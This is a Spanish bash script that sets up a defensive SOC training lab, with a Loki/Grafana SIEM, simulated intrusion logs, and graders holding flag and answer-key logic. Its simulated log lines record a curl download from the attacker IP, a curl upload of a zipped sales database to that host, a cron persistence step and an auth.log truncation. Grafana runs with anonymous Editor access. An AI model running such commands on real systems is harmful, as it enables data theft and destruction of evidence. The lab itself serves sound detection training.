#!/usr/bin/env bash
# CYBERDO RD · Defensa y Detección · Laboratorio reto-1 (preparación)
# Consejo de seguridad: antes de ejecutar un script descargado, léelo. Este es corto y está comentado.
# Úsalo solo en tu propio entorno de práctica (Killercoda o tu máquina virtual).
set -uo pipefail
LECCION="reto-1"
SEMILLA="${FLAG_SEED:-cyberdo-defensa-201}"   # el motor de CYBERDO pondrá una semilla distinta por estudiante
if [ "$(id -u)" -eq 0 ] && [ -n "${SUDO_USER:-}" ] && [ "${SUDO_USER}" != root ]; then ALUMNO="$SUDO_USER"; else ALUMNO="$(id -un)"; fi
CASA="$(getent passwd "$ALUMNO" | cut -d: -f6)"
GRUPO="$(id -gn "$ALUMNO")"
LAB="$CASA/labs/$LECCION"

# Valores reproducibles a partir de la semilla (misma semilla = mismo laboratorio y misma flag).
huella(){ printf '%s' "$SEMILLA|$LECCION|$*" | sha256sum | cut -c1-10; }
numero(){ local h; h=$(printf '%s' "$SEMILLA|$LECCION|$1" | sha256sum | cut -c1-7); echo $(( $2 + 16#$h % ($3 - $2 + 1) )); }
bandera(){ printf 'FLAG{%s_%s}' "$1" "$(huella "bandera|$1")"; }

ok(){   printf '\033[1;32m✔\033[0m %s\n' "$*"; }
mal(){  printf '\033[1;31m✘\033[0m %s\n' "$*"; }
info(){ printf '\033[1;34m›\033[0m %s\n' "$*"; }
requiere_root(){
  if [ "$(id -u)" -ne 0 ]; then
    mal "Este laboratorio necesita permisos de administrador."
    info "Vuelve a ejecutarlo terminando el comando en: | sudo bash"
    exit 1
  fi
}
del_alumno(){ chown -R "$ALUMNO:$GRUPO" "$@"; }
instalar_herramientas(){ # instalar_herramientas comando:paquete ...
  local faltan=() p
  for p in "$@"; do command -v "${p%%:*}" >/dev/null 2>&1 || faltan+=("${p##*:}"); done
  [ ${#faltan[@]} -eq 0 ] && return 0
  info "Instalando ${faltan[*]} (puede tardar un minuto)…"
  DEBIAN_FRONTEND=noninteractive apt-get update -qq >/dev/null 2>&1
  DEBIAN_FRONTEND=noninteractive apt-get install -y -qq "${faltan[@]}" >/dev/null 2>&1 \
    || { mal "No se pudieron instalar: ${faltan[*]}. Revisa tu conexión y vuelve a ejecutar el setup."; exit 1; }
}

# ---------------------------------------------------------------
# El SIEM del laboratorio: Grafana Loki (guarda y busca registros) + Grafana (la pantalla).
# Se instala desde el repositorio oficial de Grafana (apt.grafana.com) y corre como el usuario «siem»,
# sin privilegios. Grafana:  http://localhost:3000  (en español y sin contraseña: entras directo)
# Loki: http://localhost:3100   ·   desde la terminal: logcli query '{job="auth"}'
SIEM_DIR=/var/lib/cyberdo-siem
SOC_LIB=/usr/local/lib/cyberdo/soc
export LOKI_ADDR=http://localhost:3100

instalar_siem(){
  instalar_herramientas curl:curl gpg:gpg python3:python3 jq:jq
  if ! command -v loki >/dev/null || ! command -v logcli >/dev/null || [ ! -x /usr/share/grafana/bin/grafana ]; then
    info "Instalando el SIEM del laboratorio (Grafana Loki + Grafana). La primera vez tarda 1–2 minutos…"
    mkdir -p /etc/apt/keyrings
    curl -fsSL https://apt.grafana.com/gpg.key | gpg --dearmor --yes -o /etc/apt/keyrings/grafana.gpg \
      || { mal "No pude descargar la llave del repositorio de Grafana. Revisa la conexión."; exit 1; }
    echo "deb [signed-by=/etc/apt/keyrings/grafana.gpg] https://apt.grafana.com stable main" > /etc/apt/sources.list.d/grafana.list
    DEBIAN_FRONTEND=noninteractive apt-get update -qq >/dev/null 2>&1
    DEBIAN_FRONTEND=noninteractive apt-get install -y -qq loki logcli grafana >/dev/null 2>&1 \
      || { mal "No se pudo instalar Loki/Grafana. Vuelve a ejecutar el setup."; exit 1; }
  fi
  id siem >/dev/null 2>&1 || useradd --system --home-dir "$SIEM_DIR" --shell /usr/sbin/nologin siem
  [ -x /usr/local/bin/siem ] && /usr/local/bin/siem parar >/dev/null 2>&1
  rm -rf "$SIEM_DIR"; mkdir -p "$SIEM_DIR"/{loki,grafana/data,grafana/logs,grafana/plugins,prov/datasources,prov/dashboards,prov/plugins,prov/alerting,tableros} "$SOC_LIB"
  cat > "$SIEM_DIR/loki.yml" <<YML
auth_enabled: false
server: { http_listen_port: 3100, grpc_listen_port: 9096, log_level: warn }
common:
  instance_addr: 127.0.0.1
  path_prefix: $SIEM_DIR/loki
  storage: { filesystem: { chunks_directory: $SIEM_DIR/loki/chunks, rules_directory: $SIEM_DIR/loki/rules } }
  replication_factor: 1
  ring: { kvstore: { store: inmemory } }
schema_config:
  configs: [ { from: 2020-10-24, store: tsdb, object_store: filesystem, schema: v13, index: { prefix: index_, period: 24h } } ]
limits_config: { reject_old_samples: false, max_query_lookback: 0s, max_entries_limit_per_query: 20000 }
query_range: { results_cache: { cache: { embedded_cache: { enabled: true, max_size_mb: 50 } } } }
analytics: { reporting_enabled: false }
YML
  # Solo el plugin de Loki: los demás (Azure, MySQL, Elastic…) arrancan procesos y gastan ~400 MB.
  local apagar
  apagar=$(find /usr/share/grafana -name plugin.json -exec python3 -c 'import json,sys;d=json.load(open(sys.argv[1]));print(d["id"]) if d.get("backend") and d.get("executable") else None' {} \; 2>/dev/null | grep -vx loki | sort -u | paste -sd, -)
  cat > "$SIEM_DIR/grafana.ini" <<INI
[paths]
data = $SIEM_DIR/grafana/data
logs = $SIEM_DIR/grafana/logs
plugins = $SIEM_DIR/grafana/plugins
provisioning = $SIEM_DIR/prov
[server]
http_port = 3000
[auth.anonymous]
enabled = true
org_role = Editor
[auth]
disable_login_form = true
[security]
admin_password = $(huella grafana-admin)
[analytics]
reporting_enabled = false
check_for_updates = false
check_for_plugin_updates = false
[news]
news_feed_enabled = false
[plugins]
disable_plugins = $apagar
[date_formats]
default_timezone = America/Santo_Domingo
[users]
default_theme = dark
default_language = es-ES
[log]
level = warn
INI
  cat > "$SIEM_DIR/prov/datasources/loki.yml" <<YML
apiVersion: 1
datasources:
  - { name: Loki, uid: loki, type: loki, url: http://localhost:3100, access: proxy, isDefault: true, jsonData: { maxLines: 5000 } }
YML
  cat > "$SIEM_DIR/prov/dashboards/tableros.yml" <<YML
apiVersion: 1
providers:
  - { name: soc-caribe, folder: SOC Caribe, type: file, options: { path: $SIEM_DIR/tableros } }
YML
  cat > /usr/local/bin/siem <<'SIEM'
#!/usr/bin/env bash
# siem arrancar | parar | reiniciar | estado   ·   el SIEM del laboratorio (Loki + Grafana)
D=/var/lib/cyberdo-siem
listo(){ for _ in $(seq 1 90); do curl -sf http://localhost:3100/ready >/dev/null && curl -sf http://localhost:3000/api/health >/dev/null && return 0; sleep 1; done; return 1; }
parar(){ pkill -u siem -x loki 2>/dev/null; pkill -u siem -f 'grafana server' 2>/dev/null; sleep 1; pkill -9 -u siem 2>/dev/null; true; }
arrancar(){
  curl -sf http://localhost:3100/ready >/dev/null && curl -sf http://localhost:3000/api/health >/dev/null && { echo "✔ El SIEM ya está funcionando"; return 0; }
  parar
  # Totalmente desligados de la terminal (si heredan su salida, un «setup | tail» nunca termina).
  setsid runuser -u siem -- loki -config.file="$D/loki.yml" </dev/null >"$D/loki.log" 2>&1 &
  ( cd /usr/share/grafana && exec setsid runuser -u siem -- /usr/share/grafana/bin/grafana server --homepath /usr/share/grafana --config "$D/grafana.ini" ) </dev/null >"$D/grafana.log" 2>&1 &
  if listo; then echo "✔ SIEM funcionando · Grafana: http://localhost:3000 · Loki: http://localhost:3100"
  else echo "✘ El SIEM no arrancó. Últimas líneas:"; tail -n 5 "$D/loki.log" "$D/grafana.log"; return 1; fi
}
case "${1:-estado}" in
  arrancar) arrancar ;;
  parar) parar; echo "SIEM detenido" ;;
  reiniciar) parar; arrancar ;;
  estado) curl -sf http://localhost:3100/ready >/dev/null && echo "✔ Loki responde (puerto 3100)" || echo "✘ Loki no responde"
          curl -sf http://localhost:3000/api/health >/dev/null && echo "✔ Grafana responde (puerto 3000)" || echo "✘ Grafana no responde" ;;
  *) echo "Uso: siem arrancar | parar | reiniciar | estado"; exit 2 ;;
esac
SIEM
  chmod 755 /usr/local/bin/siem
  instalar_soc_py
  chown -R siem:siem "$SIEM_DIR"
  /usr/local/bin/siem arrancar >/dev/null 2>&1 || { mal "El SIEM no arrancó:"; tail -n 8 "$SIEM_DIR"/loki.log "$SIEM_DIR"/grafana.log; exit 1; }
  grep -q LOKI_ADDR /etc/profile.d/cyberdo-siem.sh 2>/dev/null || echo 'export LOKI_ADDR=http://localhost:3100' > /etc/profile.d/cyberdo-siem.sh
}

# ---------------------------------------------------------------
# soc.py: genera los registros de cada caso (con horas reales, relativas a «ahora»), los deja como
# archivos de evidencia en ~/labs/<lección>/evidencias/ y los envía a Loki con su hora original.
# El ataque es SIMULADO: el laboratorio escribe lo que habría dejado; tú solo lo investigas y lo detectas.
instalar_soc_py(){
  cat > "$SOC_LIB/soc.py" <<'PY'
# soc.py · utilidades del SOC Caribe (CYBERDO RD · defensa-201). Sin dependencias externas.
import json, os, time, urllib.request, datetime as dt

LOKI = os.environ.get("LOKI_ADDR", "http://localhost:3100")
ZONA = dt.timezone(dt.timedelta(hours=-4), "AST")   # República Dominicana: UTC-4 todo el año

class Caso:
    """Un caso: una lista de eventos (segundo relativo, etiquetas, línea). inicio = hace `atras` segundos."""
    def __init__(self, atras=3 * 3600):
        self.t0 = time.time() - atras
        self.eventos = []          # (epoch, etiquetas(dict), línea, archivo)
    def hora(self, seg): return dt.datetime.fromtimestamp(self.t0 + seg, ZONA)
    def add(self, seg, etiquetas, linea, archivo=None):
        self.eventos.append((self.t0 + seg, dict(etiquetas), linea, archivo)); return linea
    # Formatos reales
    def syslog(self, seg, host, prog, pid, msg, archivo=None, **et):
        """Línea de syslog. job="auth" (por defecto) va a auth.log; cualquier otro job, a syslog."""
        h = self.hora(seg)
        linea = f"{h:%b} {h.day:2d} {h:%H:%M:%S} {host} {prog}{f'[{pid}]' if pid else ''}: {msg}"
        et = {"job": "auth", "host": host, **et}
        return self.add(seg, et, linea, archivo or f"{host}/{'auth.log' if et['job'] == 'auth' else 'syslog'}")
    def nginx(self, seg, host, ip, metodo, ruta, estado, bytes_=512, agente="Mozilla/5.0", ref="-", **et):
        h = self.hora(seg)
        linea = f'{ip} - - [{h:%d/%b/%Y:%H:%M:%S %z}] "{metodo} {ruta} HTTP/1.1" {estado} {bytes_} "{ref}" "{agente}"'
        return self.add(seg, {"job": "nginx", "host": host, **et}, linea, f"{host}/access.log")
    def json_evento(self, seg, etiquetas, datos, archivo):
        datos = {"@timestamp": self.hora(seg).isoformat(timespec="milliseconds"), **datos}
        return self.add(seg, etiquetas, json.dumps(datos, ensure_ascii=False), archivo)
    def escribir(self, carpeta):
        """Deja cada archivo de evidencia ordenado por hora."""
        por = {}
        for ts, et, linea, arch in sorted(self.eventos, key=lambda e: e[0]):
            if arch: por.setdefault(arch, []).append(linea)
        for arch, lineas in por.items():
            ruta = os.path.join(carpeta, arch); os.makedirs(os.path.dirname(ruta), exist_ok=True)
            with open(ruta, "w") as f: f.write("\n".join(lineas) + "\n")
    def enviar(self):
        """Empuja todo a Loki (API /loki/api/v1/push), agrupado por etiquetas."""
        flujos = {}
        for ts, et, linea, _ in sorted(self.eventos, key=lambda e: e[0]):
            clave = tuple(sorted(et.items()))
            flujos.setdefault(clave, []).append([str(int(ts * 1e9)), linea])
        cuerpo = {"streams": [{"stream": dict(k), "values": v} for k, v in flujos.items()]}
        r = urllib.request.Request(LOKI + "/loki/api/v1/push", json.dumps(cuerpo).encode(), {"Content-Type": "application/json"})
        with urllib.request.urlopen(r, timeout=20) as resp: assert resp.status in (200, 204)
        return sum(len(v) for v in flujos.values())
    def rango(self, margen=600):
        ts = [e[0] for e in self.eventos]; return min(ts) - margen, max(ts) + margen

def consultar(q, desde, hasta, limite=10000):
    """Consulta LogQL sobre un rango. Devuelve ('streams', [líneas]) o ('matrix'/'vector', resultado)."""
    import urllib.parse
    url = LOKI + "/loki/api/v1/query_range?" + urllib.parse.urlencode(
        {"query": q, "start": int(desde * 1e9), "end": int(hasta * 1e9), "limit": limite, "direction": "forward", "step": "60s"})
    with urllib.request.urlopen(url, timeout=30) as r: d = json.load(r)["data"]
    if d["resultType"] == "streams":
        return "streams", [v[1] for s in d["result"] for v in s["values"]]
    return d["resultType"], d["result"]
PY
  chmod 644 "$SOC_LIB/soc.py"
}

# caso ID <<'PY' … PY  →  corre el generador del caso (Python, con `from soc import *`), deja las evidencias
# en ~/labs/<id>/evidencias/, las envía a Loki y guarda el rango de tiempo (para el comprobador).
caso(){
  mkdir -p "$LAB/evidencias"
  { echo "import sys, json; sys.path.insert(0, '$SOC_LIB'); from soc import *"
    echo "SEMILLA, LECCION = '$SEMILLA', '$LECCION'"
    cat
    echo "c.escribir('$LAB/evidencias'); n = c.enviar(); d, h = c.rango()"
    echo "json.dump({'desde': d, 'hasta': h, **(globals().get('ESPERADO') or {})}, open('$SIEM_DIR/rango-$LECCION.json', 'w'))"
    echo "print(n)"
  } > "$SIEM_DIR/caso-$LECCION.py"
  local n; n="$(python3 "$SIEM_DIR/caso-$LECCION.py")" || { mal "No pude cargar los registros del caso en el SIEM"; exit 1; }
  chmod 644 "$SIEM_DIR/rango-$LECCION.json"; rm -f "$SIEM_DIR/caso-$LECCION.py"
  ok "$n eventos cargados en el SIEM"
}

# comprobador_regla ID FLAG ARCHIVO <<'PY' … PY  →  /usr/local/bin/comprobar-ID: lee la consulta del alumno
# (~/labs/<id>/ARCHIVO), la ejecuta en Loki sobre el rango del caso y corre las pruebas del bloque PY.
# Dentro del bloque: tipo, res = correr(q) · lineas_de(res) · ok()/mal() · ATAQUE / NORMAL (listas que define el bloque).
comprobador_regla(){
  local destino="/usr/local/bin/comprobar-$1"
  { echo '#!/usr/bin/env python3'
    echo "# comprobar-$1 · ejecuta tu consulta en el SIEM y revisa si atrapa el ataque sin falsos positivos."
    echo "import sys, json, os, re; sys.path.insert(0, '$SOC_LIB'); from soc import *"
    echo "FLAG = '$2'; ARCHIVO = os.path.expanduser('$LAB/$3'); LECCION = '$1'"
    cat <<'PY'
fallos = 0
def ok(t): print("\033[1;32m✔\033[0m", t)
def mal(t):
    global fallos; fallos += 1; print("\033[1;31m✘\033[0m", t)
try:
    q = "\n".join(l for l in open(ARCHIVO).read().splitlines() if not l.strip().startswith("#")).strip()
except FileNotFoundError:
    print(f"✘ No encuentro {ARCHIVO}. Escribe ahí tu consulta y vuelve a ejecutar."); sys.exit(1)
if not q: print(f"✘ {ARCHIVO} está vacío: escribe tu consulta (las líneas con # no cuentan)."); sys.exit(1)
R = json.load(open(f"/var/lib/cyberdo-siem/rango-{LECCION}.json"))
def correr(consulta=None):
    try: return consultar(consulta or q, R["desde"], R["hasta"])
    except urllib.error.HTTPError as e:
        print("✘ Loki rechazó la consulta:", e.read().decode(errors="ignore")[:300]); sys.exit(1)
    except OSError as e:
        print("✘ El SIEM no responde. Prueba: siem arrancar"); sys.exit(1)
import urllib.error
print("Tu consulta:", q, "\n")
def final():
    print()
    if fallos == 0: print("\033[1;32m¡Eso es! Tu regla atrapa el ataque y no molesta con falsos positivos.\033[0m\nFlag de detección:", FLAG)
    else: print(f"Todavía hay {fallos} prueba(s) sin pasar. Ajusta la consulta y vuelve a ejecutar comprobar-{LECCION}."); sys.exit(1)
PY
    cat
    echo 'final()'
  } > "$destino"
  chmod 755 "$destino"
}

# ---------------------------------------------------------------
# Reto 1 · El primer turno
# Turno de noche en el Hotel Bahía Samaná. El nivel 2 dejó 12 líneas sueltas (A–L), desordenadas y
# sacadas de fuentes distintas: la VPN escribe en UTC y el reloj de la caja hotel-pos02 va atrasado.
# Hay que ordenarlas por la hora REAL y ponerle a cada una su técnica de MITRE ATT&CK.
requiere_root
instalar_siem
IP_ATACANTE="193.42.$(numero red 10 250).$(numero ip 2 250)"
DERIVA="$(numero deriva 600 900)"
CUENTAS=(soporte-ti mantenimiento backup-pos sistemas2)
CUENTA="${CUENTAS[$(numero cuenta 0 3)]}"
FLAG_RETO="$(bandera primer_turno)"
mkdir -p "$LAB"
caso <<PY
import random, hashlib, datetime as dt
r = random.Random(SEMILLA + LECCION)
c = Caso(atras=2 * 3600)
CLI, WEB, POS, ATK, D, NUEVA = "hotel-bahia", "hotel-web01", "hotel-pos02", "$IP_ATACANTE", $DERIVA, "$CUENTA"
UTC = dt.timezone.utc
puerto = lambda: r.randint(40000, 65000)
def vpn(seg, texto):
    h = c.hora(seg).astimezone(UTC)
    return c.add(seg, {"job": "vpn", "host": "hotel-vpn01", "cliente": CLI}, f"{h:%Y-%m-%dT%H:%M:%SZ} vpnd: {texto}", "hotel-vpn01/vpn.log")
def pos(seg, prog, pid, msg):   # el reloj de la caja va D segundos ATRASADO
    return c.syslog(seg - D, POS, prog, pid, msg, cliente=CLI)
def sudo(seg, host, u, cmd, f=None):
    msg = f"{u:>9} : TTY=pts/0 ; PWD=/home/{u} ; USER=root ; COMMAND={cmd}"
    return pos(seg, "sudo", None, msg) if host == POS else c.syslog(seg, host, "sudo", None, msg, cliente=CLI)
# --- Ruido normal
for h in (WEB, POS):
    for s in range(0, 7000, 600):
        (pos if h == POS else (lambda s, *a: c.syslog(s, WEB, *a, cliente=CLI)))(s + r.randint(0, 40), "CRON", r.randint(2000, 9000), "pam_unix(cron:session): session opened for user root(uid=0) by root(uid=0)")
for k in range(60):
    c.nginx(r.randint(0, 7000), WEB, f"190.167.{r.randint(1,254)}.{r.randint(1,254)}", "GET", r.choice(["/", "/habitaciones", "/reservar", "/img/playa.jpg"]), 200, r.randint(800, 9000), cliente=CLI)
for k in range(6):
    vpn(r.randint(0, 7000), f"usuario={r.choice(['gerencia', 'recepcion2', 'reservas'])} ip_publica=152.166.{r.randint(1,254)}.{r.randint(1,254)} ip_asignada=10.20.8.{r.randint(20,35)} evento=conectado")
for s in range(300, 7000, 900):
    pos(s, "posd", 880, f"venta cerrada caja=2 ticket={r.randint(10000, 99999)} total={r.randint(300, 9000)}.00 DOP")
pos(700, "systemd-timesyncd", 540, "Timed out waiting for reply from 10.20.0.1:123 (10.20.0.1).")
# --- El ataque, en su ORDEN REAL (posición: (línea, técnicas aceptadas))
P = {}
rutas = ["/admin", "/.env", "/backup", "/wp-login.php", "/old", "/config", "/api", "/test"]
for k in range(24):
    l = c.nginx(1200 + k, WEB, ATK, "GET", rutas[k % 8], 404, 153, "Mozilla/5.0 (compatible; dirbuster)", cliente=CLI)
    if k == 0: P[1] = (l, ["T1595"])
for k, u in enumerate(["admin", "gerencia", "contabilidad2", "soporte", "it", "reservas", "director", "caja"]):
    l = vpn(1800 + k * 4, f"usuario={u} ip_publica={ATK} evento=autenticacion_fallida")
    if k == 0: P[2] = (l, ["T1110"])
P[3] = (vpn(1900, f"usuario=contabilidad ip_publica={ATK} ip_asignada=10.20.8.40 evento=conectado"), ["T1078"])
P[4] = (c.syslog(1960, WEB, "sshd", 6100, f"Accepted password for contabilidad from 10.20.8.40 port {puerto()} ssh2", cliente=CLI), ["T1021", "T1078"])
P[5] = (sudo(2020, WEB, "contabilidad", "/usr/bin/cat /etc/passwd"), ["T1087"])
P[6] = (sudo(2080, WEB, "contabilidad", f"/usr/bin/curl -s -o /tmp/.u http://{ATK}:8080/u"), ["T1105"])
P[7] = (sudo(2140, WEB, "contabilidad", f"/usr/sbin/useradd -m -s /bin/bash {NUEVA}"), ["T1136"])
P[8] = (sudo(2200, WEB, "contabilidad", "/usr/bin/crontab /tmp/.u"), ["T1053"])
P[9] = (pos(2500, "sshd", 7300, f"Accepted password for {NUEVA} from 10.20.0.10 port {puerto()} ssh2"), ["T1021", "T1078"])
P[10] = (sudo(2560, POS, NUEVA, "/usr/bin/tar czf /tmp/.t.tgz /var/lib/pos/ventas.db"), ["T1560"])
P[11] = (sudo(2620, POS, NUEVA, f"/usr/bin/curl -s -T /tmp/.t.tgz http://{ATK}:8080/"), ["T1048"])
P[12] = (sudo(2700, POS, NUEVA, "/usr/bin/truncate -s 0 /var/log/auth.log"), ["T1685"])
pos(4500, "systemd-timesyncd", 540, f"Initial clock synchronization to {c.hora(4500):%a %Y-%m-%d %H:%M:%S}.091822 AST.")
c.syslog(4600, POS, "systemd-timesyncd", 540, "Contacted time server 10.20.0.1:123 (10.20.0.1).", cliente=CLI)
# Las letras se reparten al azar (fijo para cada semilla)
letras = list("ABCDEFGHIJKL"); orden = list(range(1, 13)); r.shuffle(orden)
LETRA = {pos_: letras[i] for i, pos_ in enumerate(orden)}
with open("$LAB/eventos.txt", "w") as f:
    f.write("# Las 12 líneas que dejó el nivel 2, DESORDENADAS. Cada una salió de una fuente distinta del hotel.\n")
    f.write("# Ojo: hotel-vpn01 escribe en UTC; las demás, en hora local... si su reloj está bien.\n\n")
    for i, p in enumerate(orden):
        f.write(f"{letras[i]}  {P[p][0]}\n")
h = lambda t: hashlib.sha256(f"{SEMILLA}|{t}".encode()).hexdigest()
ESPERADO = {"ORDEN": h("".join(LETRA[p] for p in range(1, 13))),
            "TEC": {str(p): [h(f"{p}|{t}") for t in P[p][1]] for p in P}}
PY
cat > /usr/local/bin/comprobar-reto-1 <<PY
#!/usr/bin/env python3
# comprobar-reto-1 · revisa tu línea de tiempo y tus técnicas.
import os, re, sys, json, hashlib
SEMILLA = "$SEMILLA"
R = json.load(open("/var/lib/cyberdo-siem/rango-reto-1.json"))
h = lambda t: hashlib.sha256(f"{SEMILLA}|{t}".encode()).hexdigest()
ARCHIVO = os.path.expanduser("$LAB/linea-de-tiempo.txt")
try: texto = open(ARCHIVO).read()
except FileNotFoundError: print("✘ No encuentro", ARCHIVO); sys.exit(1)
fila = {}
for l in texto.splitlines():
    m = re.match(r"\s*(\d{1,2})\s*=\s*([A-L])\b\s*(T\d{4})?", l.split("#")[0], re.I)
    if m: fila[int(m.group(1))] = (m.group(2).upper(), (m.group(3) or "").upper())
falta = [str(i) for i in range(1, 13) if i not in fila or not fila[i][1]]
if falta: print("✘ Falta la letra o la técnica (Txxxx) en las posiciones:", ", ".join(falta)); sys.exit(1)
orden_ok = h("".join(fila[i][0] for i in range(1, 13))) == R["ORDEN"]
tec_ok = sum(1 for i in range(1, 13) if h(f"{i}|{fila[i][1]}") in R["TEC"][str(i)])
print("\033[1;32m✔\033[0m El orden es el real" if orden_ok else "\033[1;31m✘\033[0m El orden todavía no es el real")
print(("\033[1;32m✔\033[0m" if tec_ok == 12 else "\033[1;31m✘\033[0m"), f"Técnicas correctas: {tec_ok} de 12")
if orden_ok and tec_ok == 12:
    print("\n\033[1;32m¡Turno superado! La historia está en orden y en el idioma de ATT&CK.\033[0m\nFlag del reto:", "$FLAG_RETO")
else: sys.exit(1)
PY
chmod 755 /usr/local/bin/comprobar-reto-1
{ echo "# Línea de tiempo REAL (hora local de República Dominicana), de lo primero a lo último."
  echo "# Formato:  posición = letra técnica      por ejemplo:   1 = H T1595"
  for i in $(seq 1 12); do echo "$i = "; done; } > "$LAB/linea-de-tiempo.txt"
cat > "$LAB/mision.txt" <<TXT
Reto 1 · El primer turno                                  SOC Caribe · viernes, turno de noche

Tu primer turno de noche, sola o solo. El nivel 2 investigó una intrusión en el Hotel Bahía
Samaná y te dejó 12 líneas sueltas en ~/labs/reto-1/eventos.txt, desordenadas.

Ordénalas por la hora REAL y ponle a cada una su técnica de MITRE ATT&CK (v20).
Todas están en el SIEM: búscalas para saber de qué fuente vienen y si su reloj es de fiar.
Escribe el resultado en ~/labs/reto-1/linea-de-tiempo.txt y ejecuta:   comprobar-reto-1

Este reto no trae pistas. Todo lo que necesitas está en las lecciones 1.1 a 1.5.
TXT
del_alumno "$CASA/labs"
ok "Reto 1 listo · Grafana: http://localhost:3000"
info "Empieza con: cat ~/labs/reto-1/mision.txt"
